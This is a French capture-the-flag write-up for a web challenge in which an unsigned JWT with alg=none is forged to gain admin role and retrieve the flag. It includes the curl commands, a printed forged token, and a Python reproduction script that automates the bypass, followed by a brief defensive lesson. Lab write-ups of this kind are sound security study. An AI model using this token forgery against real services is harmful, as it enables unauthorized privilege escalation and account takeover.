# Les coulisses du Balafon — Write-up

Write-up complet : contournement JWT `alg=none` vers l'espace admin.

Katagiri

3 décembre 2026

## Statut final

TERMINE — flag obtenu.

## Résumé exécutif

- Challenge : Les coulisses du Balafon, Web, 250 points.
- Accès initial : compte de démonstration `kouyate / griot2024`.
- Faille : le serveur accepte un JWT avec `alg=none` et fait confiance au rôle contenu dans le payload.
- Impact : élévation de privilèges vers le rôle admin.
- Résultat : accès à l'espace admin et récupération du flag.

| Élément | Valeur |
| --- | --- |
| Compte fourni | `kouyate / griot2024` |
| Flag | `GN{1336e99af76870cbd627c7d921d8a3e6}` |

## 1. Connexion de démonstration

```text
┌──(Katagiri㉿kali)-[~]
└─$ curl -s -c cookies.txt -X POST "http://<host>:<port>/login" \
  -d "user=kouyate&password=griot2024"
{"ok":true,"token":"<jwt_recupere>"}
```

## 2. Inspection du JWT

```text
┌──(Katagiri㉿kali)-[~]
└─$ python3 - <<'PY'
import base64, json
tok = "<jwt_recupere>"
h,p,_ = tok.split('.')
pad = lambda s: s + '='*(-len(s)%4)
print(json.loads(base64.urlsafe_b64decode(pad(h))))
print(json.loads(base64.urlsafe_b64decode(pad(p))))
PY
{'alg': 'HS256', 'typ': 'JWT'}
{'user': 'kouyate', 'role': 'user'}
```

Le rôle est porté par le token côté client.

## 3. Forge du token admin (`alg=none`)

```text
┌──(Katagiri㉿kali)-[~]
└─$ python3 - <<'PY'
import base64, json
b=lambda v: base64.urlsafe_b64encode(v).rstrip(b'=').decode()
header = {"alg":"none","typ":"JWT"}
payload = {"user":"kouyate","role":"admin"}
print(b(json.dumps(header).encode()) + '.' + b(json.dumps(payload).encode()) + '.')
PY
eyJhbGciOiAibm9uZSIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoia291eWF0ZSIsInJvbGUiOiJhZG1pbiJ9.
```

## 4. Accès admin et flag

```text
┌──(Katagiri㉿kali)-[~]
└─$ curl -s "http://<host>:<port>/admin" \
  -H "Cookie: token=eyJhbGciOiAibm9uZSIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoia291eWF0ZSIsInJvbGUiOiJhZG1pbiJ9."
... panneau admin ...
GN{1336e99af76870cbd627c7d921d8a3e6}
```

## 5. Preuve terminal

![Preuve terminal — Les coulisses du Balafon](/home/kevine/ctf/arpt-writeups/web/proof/06-balafon-terminal.png)

## 6. Script de reproduction

```python
#!/usr/bin/env python3
import base64, json, re, sys, requests

base = f"http://{sys.argv[1]}:{sys.argv[2]}"
b = lambda v: base64.urlsafe_b64encode(v).rstrip(b"=").decode()
token = b(json.dumps({"alg":"none","typ":"JWT"}).encode()) + "." + \
        b(json.dumps({"user":"kouyate","role":"admin"}).encode()) + "."

r = requests.get(f"{base}/admin", cookies={"token": token}, timeout=10)
m = re.search(r"GN\{[^}]+\}", r.text)
print(m.group(0) if m else r.status_code)
```

## Leçon

Le backend doit imposer une liste blanche d'algorithmes et rejeter `none`. Les décisions d'autorisation ne doivent pas dépendre d'un claim modifiable par le client.

---
Katagiri
